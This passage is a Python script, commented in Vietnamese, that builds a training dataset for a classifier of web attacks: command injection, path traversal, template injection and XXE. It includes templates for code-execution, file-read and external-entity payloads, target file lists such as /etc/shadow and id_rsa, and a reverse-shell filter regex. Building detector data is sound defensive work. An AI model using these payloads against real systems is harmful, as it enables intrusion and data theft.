"""Tạo dữ liệu thô cho bốn loại tấn công mới (CMDi, PathTraversal, SSTI, XXE) và mẫu hợp lệ dễ nhầm.

Chạy (chỉ cần Python >= 3.9, cần mạng ở lần đầu):
    python dataset/build_multi_attack.py

Kết quả:
    dataset/raw/{cmdi,path_traversal,ssti,xxe,benign_extra}_payloads.csv
    dataset/raw/build_stats_multi.json

Script này KHÔNG sửa dữ liệu SQLi / XSS / Benign cũ, chỉ đọc để loại trùng.
Payload chỉ được xử lý như CHUỖI: script không thực thi và không gửi payload đi đâu.
Quy tắc gán nhãn và ý nghĩa các cột: xem docs/data_dictionary.md
"""
import argparse
import collections
import csv
import itertools
import json
import pathlib
import random
import re
import sys
import tempfile
import urllib.parse
from concurrent.futures import ThreadPoolExecutor

import build_raw_dataset as base

SEED = 2027
PER_GROUP = 25          # số mẫu gốc tối đa của một nhóm biến thể, để một khuôn không lấn át cả lớp
CAP = {"CMDi": 2500, "PathTraversal": 3000, "SSTI": 1500, "XXE": 1500}
N_BENIGN = 4000
FILES = {"CMDi": ("cmdi", "CMD-"), "PathTraversal": ("path_traversal", "PTR-"), "SSTI": ("ssti", "STI-"),
         "XXE": ("xxe", "XXE-"), "Benign": ("benign_extra", "BNX-")}

_P, _S = "PayloadsAllTheThings", "SecLists"
SOURCES = {
    "CMDi": [(_P, "Command Injection/Intruder/command-execution-unix.txt"),
             (_P, "Command Injection/Intruder/command_exec.txt"), (_S, "Fuzzing/command-injection-commix.txt")],
    "PathTraversal": [(_P, "Directory Traversal/Intruder/" + f) for f in (
        "deep_traversal.txt", "directory_traversal.txt", "dotdotpwn.txt", "traversals-8-deep-exotic-encoding.txt")]
    + [(_P, "File Inclusion/Intruders/" + f) for f in ("JHADDIX_LFI.txt", "Traversal.txt", "simple-check.txt")]
    + [(_S, "Fuzzing/LFI/" + f) for f in ("LFI-Jhaddix.txt", "LFI-LFISuite-pathtotest.txt",
                                          "LFI-linux-and-windows_by-1N3@CrowdShield.txt")],
    "SSTI": [(_P, "Server Side Template Injection/Intruder/ssti.fuzz"), (_S, "Fuzzing/template-engines-expression.txt"),
             (_S, "Fuzzing/template-engines-special-vars.txt")],
    "XXE": [(_P, "XXE Injection/Intruders/XXE_Fuzzing.txt"), (_P, "XXE Injection/Intruders/xml-attacks.txt"),
            (_S, "Fuzzing/XXE-Fuzzing.txt"), (_S, "Fuzzing/XML-FUZZ.txt")],
}

# ---------------------------------------------------------------- quy tắc chấp nhận nhãn
# Webshell và reverse shell: không cần cho bài toán phân loại, lại dễ bị phần mềm diệt virus xóa file.
UNSAFE = re.compile(r"<\?php|/dev/tcp|\bnc(at)?\b.*\s-e\b|\bsocket\.socket|mkfifo|meterpreter", re.I)
COMMANDS = (r"id|whoami|uname|cat|ls|pwd|hostname|ifconfig|ip|ipconfig|netstat|ps|env|printenv|dir|type|systeminfo|tasklist|ver"
            r"|net|ping|sleep|timeout|curl|wget|head|tail|find|echo|w|who|last|df|mount|crontab|date|touch|grep|arp|route|set"
            r"|powershell|cmd|nslookup|perl|python3?|ruby|bash|sh|which|sysinfo|nc|rm|cp|mv|chmod|more|less|awk|sed|reg|start")
CMDI_OK = re.compile(r"(?:[;|&\n\r`]|\\n|\\r|\$\()\s*(?:/?(?:usr/)?(?:local/)?s?bin/)?(?:" + COMMANDS + r")(?![\w=:-])"
                     r"|\(\)\s*\{\s*:;\s*\}|\bstr1?=\$", re.I)
CMDI_NOT = re.compile(r"<!--\s*#\s*exec|\b(system|exec|shell_exec|passthru|eval|popen|phpinfo)\s*\(|\{\{", re.I)

TARGET = re.compile(r"etc.{1,9}(passwd|shadow|issue|hosts|group|security|sudoers|fstab|motd)|(boot|win|system)\.ini"
                    r"|proc.{1,9}(self|version|cpuinfo|cmdline)|id_rsa|\.htpasswd|(httpd|apache2?|php|my|nginx)\.(conf|ini|cnf)"
                    r"|(access|error)[._]log|cmd\.exe|web\.config|wp-config|\.env\b|/\.git/", re.I | re.S)
ABSOLUTE = re.compile(r"/(etc|proc|root|private/etc|var/(log|lib|mail|spool|run|adm|www)|usr/(local|lib|share|pkgsrc)"
                      r"|opt/\w+|volumes)/\S+|[a-z]:[\\/]+(boot\.ini|win\w*[\\/]|xampp|wamp|apache|program files|php|mysql|inetpub|nginx)"
                      r".*", re.I)
WRAPPER = re.compile(r"\b(php://(filter|input|stdin|fd)|file://+\S|expect://|phar://|zip://|data://text)", re.I)

SSTI_DELIM = re.compile(r"\{\{|\$\{|#\{|\*\{|@\{|@\(|<%|\{%|\{php|\{=|\[\[|\[#|<#|#set\b|^\{.+\}$|\{(if\s+)?system\(|\$(smarty|context|field|class)\.")
SSTI_SIGNAL = re.compile(
    r"\d\s*\*\s*['\"]?\d|\d\s*\+\s*\d|__\w+__|\\x5f|\bmro\b|subclasses|getclass|forname|globals|\bconfig\b|\brequest\b|\bself\b|_self\b"
    r"|runtime|freemarker|new\(\)|system|popen|\bexec|smarty|dump\(|file\.|cycler|joiner|namespace|touppercase|constructor"
    r"|\bsettings\b|constant\(|velocity|environment|registerundefined|passwd|getenv|import\(|\bT\(|_context|\$context|process\.|\.data_model", re.I)
XXE_OK = re.compile(r"<!ENTITY\s+(%\s*|&#(37|x25);\s*)?[\w.-]+\s+(SYSTEM|PUBLIC)\b"
                    r"|<!DOCTYPE\s+[\w:.-]+\s+(SYSTEM\s+|PUBLIC\s+(?P<q>['\"])(?!-//W3C)[^'\"]*(?P=q)\s+)['\"](?!about:)"
                    r"|xi:include\b[^>]*\bhref|<!ENTITY\s+\w+\s+['\"](&\w+;){2,}", re.I)


def accept(label, raw):
    """Chuỗi này, khi đứng riêng làm giá trị tham số, có đủ dấu hiệu của đúng loại tấn công không?"""
    s = base.decode(raw)
    if label == "CMDi":
        return bool(CMDI_OK.search(s)) and not CMDI_NOT.search(s)
    if label == "PathTraversal":
        flat = s.replace("\\", "/")
        climbs = len(re.findall(r"\.\.+;?/+", flat))
        odd_dots = bool(re.search(r"\.\.|\ufffd|%u|0x2e|\.\?|\?\.", s, re.I))
        return climbs >= 2 or bool(TARGET.search(s) and odd_dots) or bool(WRAPPER.search(s)) \
            or bool(ABSOLUTE.fullmatch(s.split("\x00")[0].strip()))
    if label == "SSTI":
        return bool(SSTI_DELIM.search(s) and SSTI_SIGNAL.search(s))
    return bool(XXE_OK.search(s))


def kind_of(label, raw):
    s = base.decode(raw).lower()
    has = lambda pattern: re.search(pattern, s)
    if label == "CMDi":
        if has(r"\(\)\s*\{"):
            return "shellshock"
        if has(r"\b(sleep|timeout|ping)\b"):
            return "time_based"
        if has(r"`|\$\((?!\()"):
            return "command_substitution"
        return "newline" if has(r"[\r\n]|\\n") else "command_separator"
    if label == "PathTraversal":
        if WRAPPER.search(s):
            return "stream_wrapper"
        if "\x00" in s:
            return "null_byte"
        if not has(r"\.\.|\ufffd|%u|0x2e|\.\?|\?\."):
            return "absolute_path"
        return "encoded_dot_dot" if "%" in raw or "0x" in raw.lower() or "2f" in raw.lower() else "dot_dot"
    if label == "SSTI":
        if has(r"system|popen|exec|runtime|os\b|file\.|passwd|execute|process"):
            return "code_execution"
        return "expression_probe" if has(r"\d\s*[*+]\s*'?\d") else "object_access"
    if has(r"xi:include"):
        return "xinclude"
    if not has(r"system|public"):
        return "entity_expansion"
    if has(r"<!entity\s+(%|&#)"):
        return "parameter_entity"
    return "external_url" if has(r"['\"](https?|ftp)://") else "file_read"


# ---------------------------------------------------------------- nhóm biến thể
def group_key(label, raw):
    """Khung chuỗi. Các mẫu chỉ khác độ sâu ../, dấu ngăn lệnh, tên ngẫu nhiên hoặc lớp mã hóa thì cùng nhóm."""
    s = base.decode(raw)
    if label == "CMDi":
        s = re.sub(r"\$\{?IFS\}?", " ", re.sub(r"(?<=IFS)[A-Z]{6}|[A-Z]{6}(?=\b|\$|[^A-Za-z]|$)", "", s)).lower()
        s = re.sub(r"/?(usr/)?(local/)?s?bin/", "", s)
        s = re.sub(r"(\\[nr]|[;|&\n\r`#])+", ";", re.sub(r"\$\((?!\()", ";", s))
        s = re.sub(r"\d+", "0", s)
        s = re.sub(r"[\s'\"()+%{}\\$]+", "", re.sub(r"/+(?=;|$|['\"\s])", "", s))
        hit = re.search(r";(" + COMMANDS + r").*", s)              # bỏ phần giá trị đứng trước lệnh bị chèn
        return re.sub(r";+", ";", hit.group(0) if hit else s).strip(";")
    if label == "PathTraversal":
        s = re.sub(r"\d+", "0", s.lower().replace("\\", "/").split("\x00")[0])
        for _ in range(2):
            s = re.sub(r"(.{1,40}?)\1+", r"\1", s)
        return re.sub(r"[\s'\"%]+", "", s).strip("/")
    if label == "SSTI":
        s = s[SSTI_DELIM.search(s).start():] if SSTI_DELIM.search(s) else s     # bỏ chữ đứng trước biểu thức
        s = re.sub(r"\b(abc|lab|test|zq)\b", "w", re.sub(r"\d+", "0", s.lower()))
        if re.search(r"\$\{self\.\S*os\.system", s):               # một khuôn Mako, chỉ khác đường đi tới module os
            return "mako-self-os-system"
        return re.sub(r"\s+", "", re.sub(r"(['\"`]).*?\1", "'s'", s))
    s = re.sub(r"<\?xml[^>]*>", "", s.lower())
    s = re.sub(r"(<!doctype|<!element|<!entity)(\s+%)?\s+[\w:.-]+", r"\1\2 n", s)
    s = re.sub(r"(['\"])[^'\"<>\s]*[:/.][^'\"<>\s]*\1", "target", s)          # chỉ khác file/URL đích thì cùng nhóm
    s = re.sub(r"([&%])[\w.-]+;", r"\1n;", re.sub(r"(</?)[\w-]+(?=[\s>/])", r"\1t", s))
    return re.sub(r"[\s'\"]+", "", re.sub(r"\d+", "0", re.sub(r"(https?|ftp)://[^/'\"\s>]+", "url://h", s)))


HOST = re.compile(r"(https?|ftp)://(?!(?:[\w.-]*\.)?example\b|lab\.example|127\.|localhost|192\.0\.2\.|h\b)([a-z0-9-]+(\.[a-z0-9-]+)+)", re.I)


def neutral(s):
    """Thay máy chủ có thật trong payload bằng tên miền ví dụ, để không trỏ tới hệ thống của người khác."""
    s = HOST.sub(lambda m: f"{m.group(1)}://lab.example", s)
    return re.sub(r"lab\.example/\.testing/[\w-]+\.", "lab.example/x.", s)


def make(label, text, source, ref, notes=""):
    form = "url" if label == "PathTraversal" else None
    form = None if form is None or re.match(r"https?://", text, re.I) else "payload"
    return base.record(text, label, kind_of(label, text), base.group_id(label.lower(), group_key(label, text)),
                       source, ref, notes, form=form)


FILL = ["etc/passwd", "etc/shadow", "etc/hosts", "windows/win.ini", "boot.ini", "proc/self/environ", "etc/group",
        "var/log/apache2/access.log", "windows/system32/drivers/etc/hosts", "WEB-INF/web.xml", "etc/issue"]


def public_rows(cache, label, stats):
    out, turn = [], itertools.cycle(FILL)
    for item in SOURCES[label]:
        for line in base.fetch(cache, item).split("\n"):
            line, notes = line.strip(), []
            if not line:
                continue
            # chỉ "# " và "##" là chú thích: "#{3*3}" là payload thật
            if re.match(r"#(\s|#|$)", line):
                stats[f"{label}: bỏ dòng chú thích"] += 1
                continue
            if "{FILE}" in line:
                line = line.replace("{FILE}", next(turn))
                notes.append("đã thay {FILE} của nguồn bằng tên file")
            if neutral(line) != line:
                line = neutral(line)
                notes.append("đã thay tên máy chủ thật bằng lab.example")
            if len(line) > base.MAX_LEN or "\x00" in line or re.search(r"(.)\1{40}", line):
                stats[f"{label}: bỏ dòng quá dài hoặc lặp ký tự"] += 1
            elif UNSAFE.search(base.decode(line)):
                stats[f"{label}: bỏ webshell/reverse shell"] += 1
            elif not accept(label, line):
                stats[f"{label}: bỏ vì không đủ dấu hiệu"] += 1
            else:
                out.append(make(label, line, item[0], base.ref_of(item), "; ".join(notes)))
    return out


# ---------------------------------------------------------------- mẫu tấn công tự tạo (chỉ là chuỗi, lệnh vô hại)
LAB_CMDS = ["id", "whoami", "uname -a", "cat /etc/passwd", "cat /etc/hosts", "ls -la", "ls /var/www", "pwd", "hostname", "ifconfig",
            "ip a", "netstat -an", "ps aux", "env", "printenv PATH", "dir", "dir C:\\", "type C:\\Windows\\win.ini", "ipconfig /all",
            "systeminfo", "tasklist", "ver", "net view", "net user", "ping -c 3 127.0.0.1", "ping -n 3 127.0.0.1", "sleep 5",
            "timeout 5", "curl http://lab.example/x", "wget http://lab.example/x", "head -n 5 /etc/hosts", "tail -n 5 /var/log/syslog",
            "find / -name config.php", "echo lab", "who", "last", "df -h", "mount", "crontab -l", "date", "touch /tmp/lab",
            "grep root /etc/passwd", "arp -a", "route print", "set", "whoami /priv", "powershell -c whoami", "cmd /c ver",
            "python3 --version", "which python3", "ls ~/.ssh", "cat config.php", "more win.ini", "less /etc/issue"]
LAB_CMD_TPL = ["{v};{c}", "{v}; {c}", "{v} | {c}", "{v}|{c}", "{v} && {c}", "{v}&&{c}", "{v} || {c}", "{v} & {c}", "{v}\n{c}",
               "{v}$({c})", "{v}`{c}`", "{v}';{c};'", "{v}\";{c};\"", "{v}; {c} #", "{v}|{c}&", "{v}' && {c} && '", "{v}%0a{e}",
               "{v}%3B{e}", "{v}%7C{e}", "{v};{i}", "{v}|{i}"]
LAB_VALUES = ["127.0.0.1", "lab.example", "test", "report.pdf", "10", "", "photo.jpg", "hanoi", "user01", "192.0.2.7", "backup", "a.txt"]
LAB_FILES = ["index.php", "config.php", "wp-config.php", ".env", ".git/config", "web.config", "login.php", "includes/db.php", "admin.php",
             "app/config/database.yml", "settings.py", "etc/passwd", "etc/shadow", "etc/hosts", "root/.ssh/id_rsa", "proc/self/environ",
             "windows/win.ini", "windows/system32/config/sam", "var/log/nginx/access.log", "etc/nginx/nginx.conf"]
LAB_PATH_TPL = ["php://filter/convert.base64-encode/resource={f}", "php://filter/read=string.rot13/resource={f}",
                "php://filter/read=convert.base64-encode/resource=../{f}", "PHP://Filter/convert.base64-encode/resource={f}",
                "file:///{f}", "file://localhost/{f}", "phar://uploads/avatar.jpg/{f}", "zip://uploads/a.zip%23{f}", "../../../{f}",
                "images/../../../../{f}", "/var/www/html/../../../{f}", "....//....//....//{f}", "..././..././{f}",
                "../../../../{f}%00.png", "uploads/%2e%2e/%2e%2e/%2e%2e/{f}", "..\\..\\..\\{f}", "/static/..%2f..%2f..%2f{f}",
                "lang/../../../../../{f}", "..;/..;/{f}", "docs/..%5c..%5c..%5c{f}"]
LAB_SSTI = [
    "{{{{{a}*{b}}}}}", "{{{{ {a} * {b} }}}}", "${{{a}*{b}}}", "#{{{a}*{b}}}", "<%= {a} * {b} %>", "*{{{a}*{b}}}", "@({a}*{b})", "{{{{{a}*'{b}'}}}}",
    "[[${{{a}*{b}}}]]", "{{={a}*{b}}}", "{{%= {a}*{b} %}}", "{{{{'{w}'.toUpperCase()}}}}", "{{{{'{w}'|upper}}}}{{{{{a}*{b}}}}}", "${{'{w}'.getClass()}}",
    "{{% if {a}*{b} == {a} %}}{w}{{% endif %}}", "{{% set x = {a}*{b} %}}{{{{x}}}}", "#set($x={a}*{b})$x", "${{{{{a}*{b}}}}}", "{{{{config}}}}",
    "{{{{ config['SECRET_KEY'] }}}}", "{{{{ config.SECRET_KEY }}}}", "{{{{ request.environ }}}}", "{{{{ request.application.__globals__ }}}}",
    "{{{{ self.__dict__ }}}}", "{{{{ self.__init__.__globals__ }}}}", "{{{{ ''.__class__ }}}}", "{{{{ ().__class__.__bases__[0].__subclasses__() }}}}",
    "{{{{ [].__class__.__base__.__subclasses__()[{a}] }}}}", "{{{{ '{w}'.__class__.__mro__[{d}] }}}}", "{{{{ url_for.__globals__ }}}}",
    "{{{{ url_for.__globals__['current_app'].config }}}}", "{{{{ get_flashed_messages.__globals__ }}}}", "{{{{ lipsum.__globals__['os'].popen('{c}').read() }}}}",
    "{{{{ cycler.__init__.__globals__.os.popen('{c}').read() }}}}", "{{{{ joiner.__init__.__globals__.os.popen('{c}').read() }}}}",
    "{{{{ namespace.__init__.__globals__.os.popen('{c}').read() }}}}", "{{{{ request['application']['__globals__'] }}}}",
    "{{{{ self._TemplateReference__context.cycler }}}}", "{{{{ settings.SECRET_KEY }}}}", "{{% debug %}}{{{{ settings.DATABASES }}}}",
    "{{% for k in config %}}{{{{ k }}}}{{% endfor %}}", "{{% import os %}}{{{{ os.popen('{c}').read() }}}}", "{{{{ _self }}}}", "{{{{ _self.env }}}}",
    "{{{{ _self.env.registerUndefinedFilterCallback('system') }}}}{{{{ _self.env.getFilter('{c}') }}}}", "{{{{ ['{c}']|filter('system') }}}}",
    "{{{{ ['{c}']|map('system')|join }}}}", "{{{{ dump(_context) }}}}", "{{{{ app.request.server.all|join(',') }}}}", "{{{{ constant('Twig\\\\Environment::VERSION') }}}}",
    "{{$smarty.version}}", "{{$smarty.template}}", "{{system('{c}')}}", "{{if system('{c}')}}{{/if}}", "{{$smarty.now}}{{math equation='{a}*{b}'}}",
    "<#assign x='freemarker.template.utility.Execute'?new()>${{x('{c}')}}", "${{'freemarker.template.utility.Execute'?new()('{c}')}}",
    "${{.version}}${{{a}*{b}}}", "${{.data_model.class}}", "[#assign x='freemarker.template.utility.ObjectConstructor'?new()]", "${{class.forName('java.lang.Runtime')}}",
    "${{T(java.lang.Runtime).getRuntime().exec('{c}')}}", "${{T(java.lang.System).getenv()}}", "*{{T(java.lang.Runtime).getRuntime().exec('{c}')}}",
    "__${{T(java.lang.Runtime).getRuntime().exec('{c}')}}__::.x", "#{{T(java.lang.System).getProperty('user.name')}}", "${{product.getClass().getProtectionDomain()}}",
    "#set($e='e')$e.getClass().forName('java.lang.Runtime')", "$class.inspect('java.lang.Runtime').type.getRuntime().exec('{c}')",
    "#set($rt=$x.class.forName('java.lang.Runtime'))$rt.getRuntime()", "<%= system('{c}') %>", "<%= `{c}`; File.read('/etc/hostname') %>", "<%= File.read('/etc/passwd') %>",
    "<%= Dir.entries('/') + File.stat('/').to_a %>", "<%= ENV.to_h; system('{c}') %>", "<%= self.instance_variables %>", "<%= global.process.mainModule.require('os').hostname() %>",
    "<%= process.env %>", "#{{global.process.mainModule.require('child_process').execSync('{c}')}}", "#{{process.version}}",
    "{{{{constructor.constructor('return process.env')()}}}}", "{{{{#with 's' as |x|}}}}{{{{x.constructor}}}}{{{{/with}}}}", "{{{{this.constructor.constructor('return process')()}}}}",
    "${{self.module.cache.util.os.popen('{c}').read()}}", "<% import os %>${{os.popen('{c}').read()}}", "<% x=__import__('os').popen('{c}').read() %>${{x}}",
    "{{% import subprocess %}}{{{{subprocess.check_output('{c}',shell=True)+__name__}}}}", "@(System.Environment.MachineName)", "@{{var x=System.Diagnostics.Process.GetProcesses();}}",
    "@System.IO.File.ReadAllText('C:/Windows/win.ini')@({a}*{b})", "{{php}}echo system('{c}');{{/php}}", "{{{{range.constructor('return process.pid')()}}}}",
    "{{{{ request|attr('__class__') }}}}", "{{{{ ''|attr('__class__')|attr('__mro__') }}}}", "{{{{ request.args.x|attr('__globals__') }}}}",
]
LAB_XXE = [
    "<!DOCTYPE {r} [<!ENTITY {e} SYSTEM \"{t}\">]><{r}>&{e};</{r}>",
    "<?xml version=\"1.0\"?><!DOCTYPE {r} [<!ENTITY {e} SYSTEM \"{t}\">]><{r}><{k}>&{e};</{k}></{r}>",
    "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE {r} [\n  <!ENTITY {e} SYSTEM '{t}'>\n]>\n<{r}><{k}>&{e};</{k}><{k2}>1</{k2}></{r}>",
    "<!DOCTYPE {r} [<!ELEMENT {r} ANY><!ENTITY {e} PUBLIC \"{e}\" \"{t}\">]><{r}>&{e};</{r}>",
    "<!DOCTYPE {r} [<!ENTITY % {e} SYSTEM \"{t}\">%{e};]>", "<!DOCTYPE {r} [<!ENTITY % {e} SYSTEM \"{t}\"> %{e};]><{r}><{k}>1</{k}></{r}>",
    "<!DOCTYPE {r} SYSTEM \"{t}\"><{r}/>", "<!DOCTYPE {r} PUBLIC \"-//LAB//{e}\" \"{t}\"><{r}><{k}>x</{k}></{r}>",
    "<{r} xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include parse=\"text\" href=\"{t}\"/></{r}>",
    "<{k} xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include href=\"{t}\" parse=\"text\"><xi:fallback>x</xi:fallback></xi:include></{k}>",
    "<?xml version=\"1.0\"?><!DOCTYPE svg [<!ENTITY {e} SYSTEM \"{t}\">]><svg xmlns=\"http://www.w3.org/2000/svg\"><text>&{e};</text></svg>",
    "<!DOCTYPE soap:Envelope [<!ENTITY {e} SYSTEM \"{t}\">]><soap:Envelope><soap:Body><{k}>&{e};</{k}></soap:Body></soap:Envelope>",
    "<!DOCTYPE {r} [<!ENTITY a \"lab\"><!ENTITY b \"&a;&a;&a;&a;\"><!ENTITY c \"&b;&b;&b;&b;\">]><{r}>&c;</{r}>",
    "<!DOCTYPE {r} [<!ENTITY % f SYSTEM \"{t}\"><!ENTITY % d SYSTEM \"http://lab.example/{e}.dtd\">%d;]><{r}>&s;</{r}>",
    "<!doctype {r} [<!entity {e} system \"{t}\">]><{r}>&{e};</{r}>", "<!DOCTYPE {r}[<!ENTITY {e} SYSTEM \"{t}\" NDATA {k}>]><{r} src=\"{e}\"/>",
]
XXE_TARGETS = ["file:///etc/passwd", "file:///etc/hosts", "file:///etc/hostname", "file:///c:/windows/win.ini", "file:///proc/self/environ",
               "file:///var/www/html/config.php", "file:///home/app/.env", "http://lab.example/x.dtd", "http://127.0.0.1:8080/admin", "http://192.0.2.7/latest",
               "https://lab.example/collect", "ftp://lab.example/x", "php://filter/convert.base64-encode/resource=index.php", "netdoc:///etc/passwd",
               "jar:http://lab.example/a.jar!/x", "expect://id"]


def lab_attacks(label, rng):
    pick, out = rng.choice, []
    texts = []
    if label == "CMDi":
        for c, t in itertools.product(LAB_CMDS, LAB_CMD_TPL):
            texts.append(t.format(v=pick(LAB_VALUES), c=c, e=urllib.parse.quote(c), i=c.replace(" ", "${IFS}")))
    elif label == "PathTraversal":
        texts = [t.format(f=f) for f, t in itertools.product(LAB_FILES, LAB_PATH_TPL)]
    elif label == "SSTI":
        for t in LAB_SSTI:
            for _ in range(12):
                texts.append(t.format(a=rng.randint(3, 99), b=rng.randint(3, 99), d=rng.randint(1, 3), w=pick(["abc", "lab", "test", "zq"]),
                                      c=pick(["id", "whoami", "ls", "uname -a", "hostname", "cat /etc/passwd"])))
        texts = [pick(["", "", "", "user ", "Hello ", "x=", "a@example.com "]) + t for t in texts]
    else:
        for t, target in itertools.product(LAB_XXE, XXE_TARGETS):
            for _ in range(2):
                texts.append(t.format(t=target, r=pick(["foo", "data", "order", "user", "root", "invoice", "stockCheck", "doc"]),
                                      e=pick(["xxe", "x", "ent", "file", "ext", "lab"]), k=pick(["name", "id", "email", "productId", "item"]),
                                      k2=pick(["qty", "price", "page"])))
    for text in dict.fromkeys(texts):
        if not accept(label, text):
            raise ValueError(f"mẫu tự tạo không khớp quy tắc nhãn {label}: {text!r}")
        out.append(make(label, text, "lab_generated", f"template:{label}", "chuỗi tự tạo trong lab"))
    return out


# ---------------------------------------------------------------- mẫu hợp lệ dễ nhầm với bốn loại mới
BENIGN_TPL = {
    "path_mention": [
        "File /etc/hosts dùng để làm gì?", "Em mở {sys} mà báo không có quyền, làm sao ạ?", "Where is {sys} on {os}?", "Lưu ảnh vào thư mục {dir}/{f}",
        "../{web}", "./{web}", "/{dir}/{y}/{f}", "/{dir}/{f}?v={a}", "{dir}/{f}", "C:\\Users\\{u}\\Documents\\{f}", "D:\\{dir}\\{y}\\{f}", "/home/{u}/{dir}/{f}",
        "~/{dir}/{f}", "file {f} nằm trong {dir}/{y}", "Đường dẫn tương đối ../ nghĩa là thư mục cha", "What does ../ mean in a file path?",
        "import helper from '../{web}'", "<img src=\"../{dir}/{f}\">", "Backup {dir}/ to D:\\backup\\{y}", "chép {f} từ {dir} sang {dir2} giúp mình",
        "Tài liệu {f}, trang {a}..{b}", "chờ chút... / để xem lại ...", "Chương {a}/{b}... còn tiếp", "Edit php.ini to change upload_max_filesize to {a}M",
        "Cấu hình nginx.conf cho {n} người dùng", "https://lab.example/{dir}/{y}/{f}", "/api/v{d}/files/{a}/download", "Log của app nằm ở {sys} phải không?",
        "s3://bucket/{dir}/{f}", "file_{a}..{b}.csv", "Thư mục {dir}\\{dir2} trống", "error.log đầy ổ cứng, xóa được không?",
        "Quyền mặc định của {sys} là bao nhiêu?", "Bài {a}: chỉnh {sys} trên {os}", "I edited {sys} and now {os} won't boot", "Sao lưu {sys} trước khi sửa nhé",
        "{os}: permission denied when opening {sys}", "{sys} is missing after the {os} update", "Nội dung {sys} có mấy dòng?"],
    "command_mention": [
        "Lệnh {c} trong Linux dùng để làm gì?", "How to use {c} on {os}?", "{c} vs {c2}: which is faster?", "Bài {a}: các lệnh {c}, {c2} và {c3}", "{c} command not found on {os} {a}",
        "Chạy `npm install` rồi `npm start`", "Bước {d}: cd {dir} && npm install rồi mở trình duyệt", "Dùng dấu | để nối {c} với {c2}", "pip install {pkg}; sau đó khởi động lại máy",
        "My {pet} is fast & {c} is slow", "Tom & Jerry; season {a} | HD", "Cats & dogs | pets {y}", "id: {a}; name: {u}; type: member", "sort by date | price | name", "Echo Dot {d} & {thing}",
        "sleep {a} hours & wake up fresh", "Buy {a} | get {b} free; date: {d}/{m}/{y}", "{u}; {u2}; {thing}", "Who is on the {thing} team?", "find a {thing} & set the date", "ping me at {a}h | {u}",
        "Head & Shoulders {a}0ml", "Black & Decker | type {a}", "R&D; Q&A; P&L {y}", "Giá: ${a} (giảm ${b})", "Total: $({a}+{b}) USD", "cat & {pet} food; {a} kg", "top {a} | more {thing} deals",
        "Mở cmd rồi gõ ipconfig để xem địa chỉ IP", "The `{c}` man page says it's POSIX", "last date to route the {thing}; set reminder", "Python {d}.{a} & bash scripting for beginners", "w/ {thing} | w/o {thing2}",
        "net weight: {a}g | gross: {b}g", "type A & type B; dir. {u}", "AT&T | H&M | M&S"],
    "template_mention": [
        "Xin chào {{{{ {var} }}}}, đơn hàng của bạn đã được giao", "Hello {{{{{var}}}}}!", "Dear ${{{var}}}, thanks for your order #{a}", "{{{{ {var} }}}}", "${{{var}}}", "#{{{var}}}", "<%= {var} %>",
        "Trong Vue, {{{{ {var} }}}} dùng để hiển thị dữ liệu", "How do I escape {{{{ }}}} in {eng}?", "{eng} vs {eng2}: template nào dễ học hơn?", "`Hello ${{{var}}}` is a template literal",
        "{{{{ {var}.{var2} }}}}", "{{% if {var} %}}Có hàng{{% endif %}}", "{{% for {var} in list %}}{{{{ {var} }}}}{{% endfor %}}", "Mẫu email: {{{var}}}, {{{var2}}}, {{date}}", "{{\"{var}\": {{\"id\": {a}, \"ok\": true}}}}",
        "{{\"a\": {{\"b\": {{\"c\": {a}}}}}}}", "Kích thước {a}*{b}*{n} cm", "{a} * {b} = {n}?", "Tính ({a}+{b})*{d} giúp em", "ma trận [[{a},{b}],[{d},{n}]]", "[[{thing}]]", "set {{{a}, {b}, {n}}}", "f(x) = {{x | x > {a}}}",
        "$price = ${a}", "echo \"$HOME\" in ra gì?", "{{{{ {var} | upper }}}}", "{{{{ {var} | date('d/m/Y') }}}}", "Hi {{first_name}}, your code is {n}", "Cú pháp <% %> của {eng} là gì?", "@{u} xem giúp mình nhé (@{u2})",
        "#{thing} #{pet} #{y}", "Bài tập {a}: in ra {b}*{d} bằng {eng}", "{{{{ product.price }}}} đ",
        "{{{{ {var} | lower }}}} - {{{{ {var2} | title }}}}", "{{{{ {var} | default('{thing}') }}}}", "{{{{ {var}|length }}}} sản phẩm", "{{% block {var} %}}{thing}{{% endblock %}}",
        "{{% if {var} == '{thing}' %}}{a}{{% else %}}{b}{{% endif %}}", "<% if ({var}) {{ %>{thing}<% }} %>", "<#if {var}??>${{{var}}}</#if>", "{{{{#if {var}}}}}{thing}{{{{/if}}}}",
        "{{{{ {var} | truncate({a}) }}}}", "{{% unless {var} %}}Hết hàng{{% endunless %}}"],
    "xml_text": [
        "<?xml version=\"1.0\"?><{r}><{k}>{thing}</{k}><qty>{a}</qty></{r}>", "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<{r}>\n  <{k}>{u}</{k}>\n</{r}>", "<{r}><{k}>{thing}</{k}></{r}>", "<{r} id=\"{a}\"><{k}>{b}</{k}></{r}>",
        "<!DOCTYPE html><html><head><title>{thing}</title></head><body><p>{u}</p></body></html>", "<!DOCTYPE html>", "<!DOCTYPE html PUBLIC \"-//W3C//DTD XHTML 1.0 Strict//EN\" \"http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd\">",
        "<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"{a}\" height=\"{b}\"><circle cx=\"{d}\" cy=\"{d}\" r=\"{a}\"/></svg>", "<{r}><![CDATA[{thing} & {pet}]]></{r}>", "<rss version=\"2.0\"><channel><title>{thing}</title></channel></rss>",
        "<?xml version=\"1.0\"?><!DOCTYPE {r} [<!ELEMENT {r} (#PCDATA)>]><{r}>{thing}</{r}>", "Khai báo DOCTYPE trong HTML5 viết thế nào?", "What is an XML entity? e.g. &amp;amp; and &amp;lt;", "Tom &amp; {u} &lt;{a}&gt;",
        "<soap:Envelope xmlns:soap=\"http://schemas.xmlsoap.org/soap/envelope/\"><soap:Body><{k}>{a}</{k}></soap:Body></soap:Envelope>", "<note><to>{u}</to><from>{u2}</from><body>Nhớ mang {thing}</body></note>",
        "<{r} xmlns=\"http://lab.example/schema\"><{k}>{thing}</{k}></{r}>", "XXE là lỗi gì, học ở môn nào?", "<config><port>{a}{b}</port><debug>false</debug></config>", "Sự khác nhau giữa DTD và XML Schema", "SYSTEM và PUBLIC trong DOCTYPE khác gì nhau?",
        "<url><loc>https://lab.example/{dir}/{a}</loc><lastmod>{y}-0{d}-1{d}</lastmod></url>", "<item sku=\"{a}-{b}\" price=\"{n}\"/>", "<a><b>{a}</b><c>{b}</c></a>",
